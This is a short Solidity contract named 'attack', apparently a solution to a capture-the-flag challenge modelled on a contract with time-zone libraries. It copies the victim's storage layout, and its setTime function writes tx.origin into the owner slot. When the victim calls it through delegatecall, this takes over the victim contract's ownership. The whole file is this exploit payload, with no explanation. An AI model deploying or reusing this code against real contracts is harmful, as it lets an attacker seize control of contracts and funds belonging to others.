// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract attack {
    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;
    // public library contracts
    function setTime(uint256) public {
        owner = tx.origin;

    }
}